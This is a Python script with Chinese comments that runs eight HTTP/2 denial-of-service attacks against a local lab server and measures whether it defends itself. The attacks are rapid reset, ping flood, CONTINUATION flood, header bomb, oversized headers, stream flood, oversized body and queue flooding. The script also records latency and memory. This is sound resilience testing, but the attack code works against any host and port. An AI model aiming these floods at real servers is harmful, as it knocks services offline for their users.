#!/usr/bin/env python3
"""ROADMAP 主题 11（2026-12-25）：HTTP/2 攻击面与资源耗尽度量（原始 socket，仅标准库）。

攻击序列（均针对实验用明文 H2Server：DosServer，路由 Echo / SlowDuplex）：
  rapid_reset        HEADERS(END_STREAM) + RST_STREAM(CANCEL) 快速循环       → 期望 GOAWAY(ENHANCE_YOUR_CALM)
  ping_flood         非 ACK PING 洪泛                                        → 期望 GOAWAY(ENHANCE_YOUR_CALM)
  continuation_flood HEADERS 无 END_HEADERS + 连续 CONTINUATION 超限          → 期望 GOAWAY(ENHANCE_YOUR_CALM)
  header_list_bomb   单个头块塞 2000 个自定义头                              → 期望 GOAWAY(ENHANCE_YOUR_CALM)
  oversized_block    单头块 > 16 KiB（压缩后）                               → 期望 GOAWAY(ENHANCE_YOUR_CALM)
  stream_flood       一次连接开 300 条流（只发 HEADERS，不带 END_STREAM）     → 超 100 的流 RST(REFUSED_STREAM)
  body_over_limit    5 MiB 请求体（默认上限 4 MiB）                          → 结束响应且无回显（DUBBOX_MESSAGE_TOO_LARGE）
  duplex_queue_base  SlowDuplex 入站队列灌 2000 条消息                       → 期望 RST(ENHANCE_YOUR_CALM)
同时在每次攻击前后做正常 Echo 请求探针（延迟 p50/p99、成功率）与服务器 RSS 峰值采样。

用法：python3 attack.py --host 127.0.0.1 --port 18080 --pid 12345 --out results/after.jsonl
"""
import argparse
import json
import os
import socket
import subprocess
import sys
import threading
import time
from collections import OrderedDict

PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
HASH = "a4f44c04c3d9ec5208eb34f635373dc29bebf0ae76f1021011e656ddcb8b97ff"

GOAWAY_PROTOCOL_ERROR = 0x01
GOAWAY_COMPRESSION_ERROR = 0x09
GOAWAY_ENHANCE_YOUR_CALM = 0x0B
RST_CANCEL = 0x08
RST_REFUSED_STREAM = 0x07


# ---------------- HPACK 最小编码（字面量、新名字、不索引、无 Huffman） ----------------

def _prefixed_int(n, prefix_bits, first_bits):
    max_ = (1 << prefix_bits) - 1
    if n < max_:
        return bytes([first_bits | n])
    out = bytearray([first_bits | max_])
    n -= max_
    while n >= 128:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n)
    return bytes(out)


def _str_bytes(b):
    return _prefixed_int(len(b), 7, 0) + b


def literal(name, value):
    return b"\x00" + _str_bytes(name.encode()) + _str_bytes(value.encode())


def request_block(path, extra=None):
    h = OrderedDict()
    h[":method"] = "POST"
    h[":scheme"] = "http"
    h[":authority"] = "127.0.0.1"
    h[":path"] = path
    h["content-type"] = "application/dubbox+proto"
    h["dubbox-version"] = "1"
    h["dubbox-deadline"] = str(int(time.time() * 1000) + 60000)
    h["dubbox-schema-hash"] = HASH
    if extra:
        h.update(extra)
    out = bytearray()
    for k, v in h.items():
        out += literal(k, v)
    return bytes(out)


def frame(ftype, flags, stream_id, payload=b""):
    h = bytearray(9)
    n = len(payload)
    h[0] = (n >> 16) & 0xFF
    h[1] = (n >> 8) & 0xFF
    h[2] = n & 0xFF
    h[3] = ftype
    h[4] = flags
    h[5] = (stream_id >> 24) & 0x7F
    h[6] = (stream_id >> 16) & 0xFF
    h[7] = (stream_id >> 8) & 0xFF
    h[8] = stream_id & 0xFF
    return bytes(h) + payload


class RawH2:
    """原始 HTTP/2 客户端：只解析必要帧（GOAWAY/RST/DATA/HEADERS），用于攻击与探针。"""

    def __init__(self, host, port, timeout=2.0):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(0.05)
        self.buf = bytearray()
        self.sock.sendall(PREFACE + frame(0x04, 0, 0, b""))
        self.goaway = None  # (last_stream_id, code, debug)
        self.rsts = {}      # stream_id -> code
        self.ended = set()
        self.data_bytes = 0
        self.headers_seen = 0
        self.eof = False
        self.broken = False

    def send(self, data):
        if self.broken:
            return False
        try:
            self.sock.sendall(data)
            return True
        except OSError:
            self.broken = True
            return False

    def _parse(self):
        progressed = True
        while progressed and len(self.buf) >= 9:
            progressed = False
            n = (self.buf[0] << 16) | (self.buf[1] << 8) | self.buf[2]
            if len(self.buf) < 9 + n:
                break
            ftype = self.buf[3]
            flags = self.buf[4]
            sid = ((self.buf[5] & 0x7F) << 24) | (self.buf[6] << 16) | (self.buf[7] << 8) | self.buf[8]
            payload = bytes(self.buf[9:9 + n])
            del self.buf[:9 + n]
            progressed = True
            if ftype == 0x07 and len(payload) >= 8:  # GOAWAY
                last = ((payload[0] & 0x7F) << 24) | (payload[1] << 16) | (payload[2] << 8) | payload[3]
                code = (payload[4] << 24) | (payload[5] << 16) | (payload[6] << 8) | payload[7]
                self.goaway = (last, code, payload[8:].decode("utf-8", "replace"))
            elif ftype == 0x03 and len(payload) >= 4:  # RST_STREAM
                code = (payload[0] << 24) | (payload[1] << 16) | (payload[2] << 8) | payload[3]
                self.rsts[sid] = code
            elif ftype == 0x01:  # HEADERS
                self.headers_seen += 1
                if flags & 0x01:
                    self.ended.add(sid)
            elif ftype == 0x00:  # DATA
                self.data_bytes += n
                if flags & 0x01:
                    self.ended.add(sid)

    def drain(self, wait_ms=300):
        deadline = time.time() + wait_ms / 1000.0
        while time.time() < deadline:
            self._parse()
            try:
                chunk = self.sock.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                self.eof = True
                break
            if not chunk:
                self.eof = True
                break
            self.buf += chunk
        self._parse()

    def wait_for(self, cond, timeout_ms=2000):
        deadline = time.time() + timeout_ms / 1000.0
        while time.time() < deadline:
            self._parse()
            if cond(self):
                return True
            try:
                chunk = self.sock.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                self.eof = True
                break
            if not chunk:
                self.eof = True
                break
            self.buf += chunk
        self._parse()
        return cond(self)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


# ---------------- 服务器侧资源采样（DosServer 每 20ms 写一行 stats：epoch_ms heap_kb threads active_streams） ----------------

class StatsSampler(threading.Thread):
    def __init__(self, path, interval=0.015):
        super().__init__(daemon=True)
        self.path = path
        self.interval = interval
        self.base = (0, 0, 0)
        self.peak_heap = 0
        self.peak_threads = 0
        self._stop = threading.Event()

    @staticmethod
    def _read_last(path):
        last = None
        try:
            with open(path, "r") as f:
                for line in f:
                    parts = line.split()
                    if len(parts) == 4:
                        last = (int(parts[1]), int(parts[2]), int(parts[3]))
        except Exception:
            pass
        return last

    def run(self):
        last = self._read_last(self.path)
        self.base = last if last else (0, 0, 0)
        self.peak_heap = self.base[0]
        self.peak_threads = self.base[1]
        while not self._stop.is_set():
            v = self._read_last(self.path)
            if v:
                self.peak_heap = max(self.peak_heap, v[0])
                self.peak_threads = max(self.peak_threads, v[1])
            time.sleep(self.interval)

    def stop(self):
        self._stop.set()
        self.join(timeout=1)
        if self.peak_heap == 0:
            self.peak_heap = self.base[0]
        if self.peak_threads == 0:
            self.peak_threads = self.base[1]


# ---------------- 攻击序列 ----------------

def attack_rapid_reset(host, port, n=1000):
    c = RawH2(host, port)
    block = request_block("/dubbox.test.v1.Dos/Echo")
    t0 = time.time()
    sent = 0
    for i in range(n):
        sid = 2 * i + 1
        ok = c.send(frame(0x01, 0x04 | 0x01, sid, block) + frame(0x03, 0, sid, b"\x00\x00\x00\x08"))
        if not ok:
            break
        sent += 1
    c.wait_for(lambda x: x.goaway is not None, 1500)
    c.drain(200)
    elapsed = (time.time() - t0) * 1000
    res = {
        "streams_opened_reset": sent,
        "goaway": c.goaway[1] if c.goaway else None,
        "goaway_debug": c.goaway[2] if c.goaway else None,
        "rsts_received": len(c.rsts),
        "eof": c.eof,
        "elapsed_ms": round(elapsed, 1),
    }
    c.close()
    return res


def attack_ping_flood(host, port, n=1000):
    c = RawH2(host, port)
    payload = b"\x00" * 8
    sent = 0
    for i in range(n):
        if not c.send(frame(0x06, 0, 0, payload)):
            break
        sent += 1
    c.wait_for(lambda x: x.goaway is not None, 1500)
    c.drain(200)
    res = {
        "pings_sent": sent,
        "goaway": c.goaway[1] if c.goaway else None,
        "goaway_debug": c.goaway[2] if c.goaway else None,
        "eof": c.eof,
    }
    c.close()
    return res


def attack_continuation_flood(host, port, frames=64, chunk=8192):
    c = RawH2(host, port)
    block = request_block("/dubbox.test.v1.Dos/Echo")
    # HEADERS 不带 END_HEADERS（0x04）：等待 CONTINUATION
    c.send(frame(0x01, 0x00, 1, block))
    sent_bytes = len(block)
    frames_sent = 0
    for i in range(frames):
        if not c.send(frame(0x09, 0x00, 1, b"a" * chunk)):
            break
        frames_sent += 1
        sent_bytes += chunk
    c.wait_for(lambda x: x.goaway is not None, 1500)
    c.drain(200)
    res = {
        "continuation_frames_sent": frames_sent,
        "bytes_sent": sent_bytes,
        "goaway": c.goaway[1] if c.goaway else None,
        "goaway_debug": c.goaway[2] if c.goaway else None,
        "eof": c.eof,
    }
    c.close()
    return res


def attack_header_list_bomb(host, port, count=2000):
    # 2000 个自定义头（编号 + 小值）：压缩后 ~40 KiB，解码后头数量超上限
    block = request_block("/dubbox.test.v1.Dos/Echo")
    extra = bytearray()
    for i in range(count):
        extra += literal("x-h-%d" % i, "v")
    payload = block + bytes(extra)
    c = RawH2(host, port)
    c.send(frame(0x01, 0x04 | 0x01, 1, payload))
    c.wait_for(lambda x: x.goaway is not None or x.eof, 1500)
    c.drain(200)
    res = {
        "headers_in_block": count,
        "block_bytes": len(payload),
        "goaway": c.goaway[1] if c.goaway else None,
        "goaway_debug": c.goaway[2] if c.goaway else None,
        "responded_headers": c.headers_seen,
        "eof": c.eof,
    }
    c.close()
    return res


def attack_oversized_block(host, port, size=65536):
    # 单头块压缩后 64 KiB（远大于 SETTINGS_MAX_HEADER_LIST_SIZE 16 KiB），不做合法解码
    c = RawH2(host, port)
    c.send(frame(0x01, 0x04 | 0x01, 1, literal("x-big", "a" * (size - 20))))
    c.wait_for(lambda x: x.goaway is not None or x.eof, 1500)
    c.drain(200)
    res = {
        "block_bytes": size,
        "goaway": c.goaway[1] if c.goaway else None,
        "goaway_debug": c.goaway[2] if c.goaway else None,
        "eof": c.eof,
    }
    c.close()
    return res


def attack_stream_flood(host, port, n=300):
    c = RawH2(host, port)
    block = request_block("/dubbox.test.v1.Dos/Echo")
    opened = 0
    for i in range(n):
        if not c.send(frame(0x01, 0x04, 2 * i + 1, block)):  # END_HEADERS，无 END_STREAM
            break
        opened += 1
    c.drain(500)
    refused = sum(1 for v in c.rsts.values() if v == RST_REFUSED_STREAM)
    res = {
        "streams_opened": opened,
        "refused_rst": refused,
        "rst_total": len(c.rsts),
        "goaway": c.goaway[1] if c.goaway else None,
        "eof": c.eof,
    }
    c.close()
    return res


def attack_body_over_limit(host, port, total=5 * 1024 * 1024):
    c = RawH2(host, port)
    block = request_block("/dubbox.test.v1.Dos/Echo")
    c.send(frame(0x01, 0x04, 1, block))  # no END_STREAM
    chunk = b"\x11" * 16384
    sent = 0
    while sent + len(chunk) < total:
        if not c.send(frame(0x00, 0, 1, chunk)):
            break
        sent += len(chunk)
    tail = total - sent
    if tail > 0 and not c.broken:
        c.send(frame(0x00, 0x01, 1, b"\x11" * tail))
    c.wait_for(lambda x: 1 in x.ended or x.eof, 5000)
    c.drain(200)
    res = {
        "request_bytes": total,
        "response_ended": 1 in c.ended,
        "response_data_bytes": c.data_bytes,
        "echoed": c.data_bytes >= total,
        "goaway": c.goaway[1] if c.goaway else None,
        "eof": c.eof,
    }
    c.close()
    return res


def attack_duplex_queue(host, port, n=2000):
    c = RawH2(host, port)
    block = request_block("/dubbox.test.v1.Dos/SlowDuplex")
    c.send(frame(0x01, 0x04, 1, block))  # 无 END_STREAM → 全双工建流
    c.wait_for(lambda x: x.headers_seen > 0, 1500)
    msg = frame(0x00, 0, 1, b"\x00\x00\x00\x00\x04\x01\x02\x03\x04")
    sent = 0
    for i in range(n):
        if not c.send(msg):
            break
        sent += 1
    c.wait_for(lambda x: c.rsts.get(1) is not None, 3000)
    c.drain(200)
    res = {
        "messages_sent": sent,
        "rst_stream1": c.rsts.get(1),
        "goaway": c.goaway[1] if c.goaway else None,
        "eof": c.eof,
    }
    c.close()
    return res


# ---------------- 正常请求探针 ----------------

def probe_normal(host, port, count=60):
    lat = []
    ok = 0
    try:
        c = RawH2(host, port, timeout=1.0)
    except OSError as e:
        return {"ok": 0, "count": count, "error": str(e)}
    block = request_block("/dubbox.test.v1.Dos/Echo")
    for i in range(count):
        sid = 2 * i + 1
        t0 = time.perf_counter()
        if not c.send(frame(0x01, 0x04 | 0x01, sid, block)):
            break
        if c.wait_for(lambda x, s=sid: s in x.ended, 1000):
            lat.append((time.perf_counter() - t0) * 1000)
            ok += 1
    c.close()
    lat.sort()
    if not lat:
        return {"ok": 0, "count": count}
    p50 = lat[int(len(lat) * 0.50) - 1 if len(lat) > 1 else 0]
    p99 = lat[max(0, int(len(lat) * 0.99) - 1)]
    return {"ok": ok, "count": count, "p50_ms": round(p50, 3), "p99_ms": round(p99, 3)}


ATTACKS = [
    ("rapid_reset", attack_rapid_reset),
    ("ping_flood", attack_ping_flood),
    ("continuation_flood", attack_continuation_flood),
    ("header_list_bomb", attack_header_list_bomb),
    ("oversized_block", attack_oversized_block),
    ("stream_flood", attack_stream_flood),
    ("body_over_limit", attack_body_over_limit),
    ("duplex_queue_base", attack_duplex_queue),
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--pid", type=int, default=0, help="保留参数（本机 sandbox 禁用 ps）")
    ap.add_argument("--stats", default="", help="DosServer 的 stats 文件（heap_kb / threads / active_streams 采样）")
    ap.add_argument("--out", required=True)
    ap.add_argument("--probes", type=int, default=60)
    args = ap.parse_args()

    os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
    rows = []
    base_probe = probe_normal(args.host, args.port, args.probes)
    rows.append({"attack": "probe_before", **base_probe})
    print(json.dumps({"attack": "probe_before", **base_probe}), flush=True)

    for name, fn in ATTACKS:
        sampler = StatsSampler(args.stats) if args.stats else None
        if sampler:
            sampler.start()
        try:
            metrics = fn(args.host, args.port)
        except Exception as e:  # 攻击脚本自身异常也要落盘
            metrics = {"error": repr(e)}
        if sampler:
            sampler.stop()
            metrics["heap_base_kb"] = sampler.base[0]
            metrics["heap_peak_kb"] = sampler.peak_heap
            metrics["heap_delta_kb"] = max(0, sampler.peak_heap - sampler.base[0])
            metrics["threads_peak"] = sampler.peak_threads
        row = {"attack": name, **metrics}
        rows.append(row)
        print(json.dumps(row), flush=True)
        # 每个攻击后做一次正常探针，确认服务仍可服务
        p = probe_normal(args.host, args.port, min(10, args.probes))
        rows.append({"attack": name + "_probe_after", **p})
        print(json.dumps({"attack": name + "_probe_after", **p}), flush=True)

    after = probe_normal(args.host, args.port, args.probes)
    rows.append({"attack": "probe_after_all", **after})
    print(json.dumps({"attack": "probe_after_all", **after}), flush=True)

    with open(args.out, "w") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
    print("WROTE " + args.out, flush=True)


if __name__ == "__main__":
    sys.exit(main())